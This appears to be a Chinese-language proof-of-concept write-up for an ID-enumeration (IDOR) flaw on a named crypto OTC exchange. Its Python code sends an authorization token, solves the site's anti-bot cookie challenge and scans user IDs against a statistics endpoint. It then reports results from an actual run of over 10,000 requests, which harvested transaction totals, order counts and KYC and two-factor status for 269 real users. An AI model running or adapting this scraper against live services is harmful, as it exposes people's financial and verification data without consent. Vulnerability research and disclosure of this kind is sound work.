核心代码骨架（requests）：

B='https://aeget.com'; T=open('t.txt').read().strip()
CH=re.compile(r'document\.cookie = "fl_js_validator_269=([^;"]+);')
s=requests.Session()
s.headers.update({'User-Agent':UA,'platform':'web','version':'1.0.0','lang':'zh','tenantId':'0',
                  'Authorization':T,'Origin':B,'Referer':B+'/account/profile/security',
                  'accept':'application/json, text/plain, */*'})

def solve(s):
    for _ in range(4):
        r=s.get(B+'/otc/user/statistic?userId=80326459',timeout=20)
        if len(r.content)==278 and 'fl_js_validator' in r.text:
            m=CH.search(r.text)
            if m:
                s.cookies.set('fl_js_validator_269',m.group(1),domain='aeget.com',path='/'); continue
        return r
    return r

# 扫描：GET /otc/user/statistic?userId=%d
# 判据：json.loads(r.text)['code']==0 and ['data'] is not None
# 反爬：再次出现 278B 挑战 -> 重解 cookie 后跳过该 id 或重试
# 阴性对照：userId=999999999 与本人 id 回 data:null；无 Authorization 回 403/0B
# 边界：userId=a,b 回 Interval Service Error；userId[]=a 回 invalid_userId；POST 回 405

实测规模：9205 请求 / 941s（4 worker, 0.08s sleep）→ 226 命中；累计 10072 请求 → 269 用户，
totalTransactionAmount 合计 2,475,879.2743 USDT，allOrders 12,891 / completedOrders 8,783，
KYC=true 266、邮箱认证 218、手机认证 257、双认证 206、近 30 天有成交 46、≥5 万 USDT 9 个。
响应头 X-Ratelimit-Burst-Capacity: 10000、X-Ratelimit-Remaining: 9999，证明服务端未限流。